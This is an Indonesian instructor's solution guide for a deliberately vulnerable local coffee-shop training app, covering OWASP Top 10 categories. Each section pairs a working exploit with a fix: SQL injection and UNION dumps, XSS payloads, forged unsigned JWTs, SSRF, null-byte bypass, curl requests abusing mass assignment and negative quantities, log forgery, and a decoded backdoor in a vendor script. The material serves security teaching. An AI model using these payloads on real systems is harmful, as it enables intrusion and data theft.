# Panduan Solusi Kopi Rentan (KHUSUS INSTRUKTUR)

Setiap bagian berisi cara eksploitasi dan **cara memperbaikinya**, untuk sesi pembahasan setelah latihan.

---

## Tutorial — Papan Skor
**Eksploitasi:** buka `/static/app.js`, cari objek `routes`. Ada rute `/papan-skor` dan `/administrasi` yang tidak
ada di menu. Buka `http://127.0.0.1:3000/#/papan-skor`.
**Pelajaran:** menyembunyikan tautan bukan kontrol keamanan (*security through obscurity*).

---

## A01:2025 Broken Access Control

### Intip Keranjang Tetangga (IDOR)
Login sebagai siapa saja → DevTools → Application → Session Storage → ubah `bid` menjadi `1`, buka halaman keranjang.
Atau: `GET /api/basket/1` dengan token Anda.
**Perbaikan:** ambil keranjang berdasarkan `user_id` dari token, bukan dari ID yang dikirim klien.

### Pintu Admin Tanpa Kunci
Login sebagai customer, buka `#/administrasi` (atau `GET /api/admin/users`). API hanya memeriksa "sudah login".
**Perbaikan:** periksa peran (`role == "admin"`) di sisi server untuk setiap endpoint admin (deny by default).

### Daftar Langsung Jadi Bos (mass assignment)
```bash
curl -X POST localhost:3000/api/register -H 'Content-Type: application/json' \
  -d '{"email":"saya@x.id","password":"rahasia","role":"admin"}'
```
**Perbaikan:** gunakan allowlist field yang boleh diisi pengguna; peran ditetapkan server.

### Kurir Internal (SSRF)
`/ftp/catatan-dev.txt` menyebut `/internal/kunci-admin` (hanya dari localhost). Di Profil, isi URL foto:
`http://127.0.0.1:3000/internal/kunci-admin`. Server mengambilnya dan menampilkan isinya di pesan error.
**Perbaikan:** allowlist domain/skema, blokir alamat internal (127.0.0.0/8, 10/8, 169.254/16, ::1, dll) setelah
resolusi DNS, jangan tampilkan isi respons, dan unduh gambar lewat layanan terpisah.

---

## A02:2025 Security Misconfiguration

### Mode Debug Lupa Dimatikan
`GET /api/health?verbose=1` → membocorkan `jwt_secret`, path database, versi Python.
**Perbaikan:** matikan fitur debug di produksi, jangan pernah kirim rahasia di respons.

### Dokumen Rahasia
Tautan di "Tentang Kami" mengarah ke `/ftp/pengumuman.md`. Buka `/ftp/` → directory listing aktif → `akuisisi-rahasia.md`.
(`/robots.txt` juga memberi tahu `/ftp` dan `/logs`.)
**Perbaikan:** matikan directory listing, jangan simpan dokumen sensitif di web root.

### Lolos Filter Ekstensi (poison null byte)
`/ftp/kopi-config.bak` → 403. Gunakan `/ftp/kopi-config.bak%2500.md`.
`%25` didekode menjadi `%`, sehingga filter melihat nama berakhiran `.md`; kode lalu mendekode lagi `%00` menjadi
null byte dan memotong nama file.
**Perbaikan:** normalisasi/dekode input **sebelum** validasi, gunakan allowlist nama file, jangan dekode dua kali.

---

## A03:2025 Software Supply Chain Failures

### Library Pihak Ketiga Bermasalah
Buka `/static/vendor/kopi-analytics.min.js`. Ada array `_0xk` berisi base64:
`atob("L2FwaS92ZW5kb3IvY29sbGVjdA==") + atob("P2s9") + atob("a3JfYmFja2Rvb3JfMjAyNg==")`
= `/api/vendor/collect?k=kr_backdoor_2026` → seluruh email & hash kata sandi bocor.
**Perbaikan:** review dependensi pihak ketiga, pin versi, gunakan Subresource Integrity (SRI), SBOM, dan pemindai
dependensi; batasi endpoint yang bisa ditambahkan library.

### Paket Palsu
`/ftp/requirements.txt` berisi `reqeusts==2.31.0` (typosquatting dari `requests`). Laporkan `reqeusts` di halaman Tentang Kami.
**Perbaikan:** lockfile dengan hash (`pip install --require-hashes`), registry internal, pemeriksaan nama paket di CI.

---

## A04:2025 Cryptographic Failures

### Hash Lemah
Dapatkan hash budi (via UNION SQLi, backdoor, atau API admin): `0571749e2ac330a7455809c6b0e7af90` = MD5 dari `sunshine`
(cari di CrackStation/hashcat dengan rockyou). Login `budi@kopirentan.id` / `sunshine`.
**Perbaikan:** gunakan Argon2id/bcrypt/scrypt dengan salt.

### Kupon Buatan Sendiri
Kupon `RElTS09OLTEw` adalah base64 dari `DISKON-10`. Buat `DISKON-100` → `RElTS09OLTEwMA==` dan pakai saat checkout.
**Perbaikan:** encoding bukan enkripsi. Simpan kupon di database atau tanda tangani dengan HMAC, validasi di server.

---

## A05:2025 Injection

### Masuk Tanpa Kata Sandi
Email: `admin@kopirentan.id'--`, kata sandi apa saja. Atau `' OR 1=1--`.
**Perbaikan:** parameterized query.

### Bongkar Database
Cari:
```
zzz') UNION SELECT id,email,password,role,'x' FROM users--
```
Email muncul sebagai nama produk dan hash sebagai deskripsi. Petunjuk jumlah kolom: kirim `'` dan lihat query di error.
**Perbaikan:** parameterized query, jangan tampilkan error SQL.

### XSS Pencarian (DOM)
Cari `<img src=x onerror=alert(1)>`. Kata kunci dirender dengan `innerHTML`.
**Perbaikan:** gunakan `textContent`, encoding output, Content-Security-Policy.

### XSS Ulasan (stored)
Login, buka produk, kirim ulasan `<img src=x onerror=alert('xss')>`. Muncul untuk semua pengunjung.
**Perbaikan:** encoding output saat render, sanitasi (DOMPurify) jika HTML memang diperlukan, CSP.

---

## A06:2025 Insecure Design

### Belanja Malah Dibayar
```bash
curl -X POST localhost:3000/api/basket/items -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{"product_id":5,"qty":-10}'
```
Lalu checkout dengan dompet → total negatif, saldo bertambah.
**Perbaikan:** validasi aturan bisnis di server (qty ≥ 1, total ≥ 0), threat modeling saat desain.

### Pertanyaan Keamanan yang Tidak Aman
Ulasan Siti di produk "Kintamani Bali": "Kucingku si **Mochi**…". Lupa Kata Sandi → `siti@kopirentan.id` → jawaban `Mochi`.
**Perbaikan:** jangan pakai pertanyaan keamanan; gunakan reset via email/token sekali pakai + MFA + rate limit.

---

## A07:2025 Authentication Failures

### Kata Sandi Bawaan
`admin@kopirentan.id` / `admin123` (brute force tanpa rate limit, atau crack hash `0192023a7bbd73250516f069df18b500`).
**Perbaikan:** tidak ada kredensial bawaan, kebijakan kata sandi, rate limit & lockout, MFA.

### Token Tanpa Tanda Tangan
Ambil `token` dari Local Storage. Buat token baru:
- header `{"alg":"none","typ":"JWT"}` → base64url
- payload `{"id":4,"email":"ceo@kopirentan.id","role":"admin"}` → base64url
- token = `header.payload.` (titik di akhir, signature kosong)

Simpan ke Local Storage `token`, refresh halaman → Anda masuk sebagai CEO. (Petunjuk tambahan: `kopi-config.bak`
menyebut `"none"` sebagai algoritma yang diizinkan.)
**Perbaikan:** pakai library JWT tepercaya dan tetapkan algoritma yang diizinkan secara eksplisit (`algorithms=["HS256"]`).

---

## A08:2025 Software or Data Integrity Failures

### Member Gold Gratisan
Cookie `keanggotaan` = base64 dari `{"email": "...", "tier": "basic"}`. Ganti `tier` menjadi `gold`, encode ulang,
set cookie, buka Profil → produk "Kopi Emas Edisi Rahasia" terbuka.
**Perbaikan:** simpan status keanggotaan di server, atau tanda tangani cookie (HMAC / itsdangerous) dan verifikasi.

---

## A09:2025 Security Logging & Alerting Failures

### Log yang Terlalu Jujur
`/logs/access.log` berisi request lama `GET /api/v1/login?email=rina@kopirentan.id&password=R1na!Kopi%232026`.
`%23` = `#`, jadi kata sandinya `R1na!Kopi#2026`. Login sebagai Rina.
Perhatikan juga: percobaan login gagal berulang dari 10.0.0.77 tidak memicu peringatan apa pun.
**Perbaikan:** jangan kirim kredensial lewat query string, jangan log data sensitif, lindungi akses log, buat alert untuk brute force.

### Pemalsuan Log
Kirim Kritik & Saran dengan baris baru:
```bash
curl -X POST localhost:3000/api/feedback -H 'Content-Type: application/json' \
  -d '{"comment":"mantap\n[2026-12-10 10:00:00] INFO login berhasil: ceo@kopirentan.id","rating":5}'
```
Lihat `/logs/app.log`: ada entri palsu yang tampak asli.
**Perbaikan:** encode/escape CR-LF sebelum menulis log, gunakan log terstruktur (JSON).

---

## A10:2025 Mishandling of Exceptional Conditions

### Error yang Terlalu Banyak Bicara
`GET /api/products/abc` → `int("abc")` melempar ValueError → stack trace lengkap + path database.
**Perbaikan:** validasi input, error handler global yang mengembalikan pesan generik dan mencatat detail hanya di log server.

### Gagal Tapi Lolos (fail-open)
Isi keranjang, lalu checkout dengan metode kartu tetapi tanpa field `expiry`:
```bash
curl -X POST localhost:3000/api/checkout -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{"payment":{"method":"card","card":"4111111111111111"}}'
```
`payment["expiry"]` melempar KeyError → blok `except` menganggap pembayaran berhasil.
**Perbaikan:** **fail closed** — exception di jalur keamanan/pembayaran harus menolak transaksi.
